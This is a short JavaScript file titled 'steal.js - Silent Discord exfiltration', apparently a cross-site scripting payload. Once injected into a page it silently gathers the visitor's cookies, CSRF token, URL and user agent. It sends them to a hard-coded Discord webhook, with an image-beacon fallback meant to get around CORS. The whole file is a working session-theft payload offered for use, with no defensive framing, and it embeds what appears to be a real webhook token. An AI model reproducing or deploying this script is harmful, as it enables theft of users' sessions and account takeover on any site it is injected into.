// steal.js - Silent Discord exfiltration
(function() {
    // Collect all the goods
    var data = {
        cookies: document.cookie,
        csrf: document.querySelector('[name=csrf_token]') ? document.querySelector('[name=csrf_token]').value : 'none',
        url: window.location.href,
        userAgent: navigator.userAgent,
        timestamp: new Date().toISOString()
    };
    
    // Send to Discord webhook
    fetch('https://discord.com/api/webhooks/1474521462311489758/X1RqHksNsI-BAI9t7ypyVkCm3PPMJiHy03NF7NEUW_z5Tv-6hd-V8GfIozF_7y8tlepK', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify({
            content: '```\nCookies: ' + data.cookies + '\nCSRF: ' + data.csrf + '\nURL: ' + data.url + '\n```'
        })
    });
    
    // Also try image beacon (bypass CORS)
    var img = new Image();
    img.src = 'https://discord.com/api/webhooks/1474521462311489758/X1RqHksNsI-BAI9t7ypyVkCm3PPMJiHy03NF7NEUW_z5Tv-6hd-V8GfIozF_7y8tlepK?content=' + encodeURIComponent(JSON.stringify(data));
})();
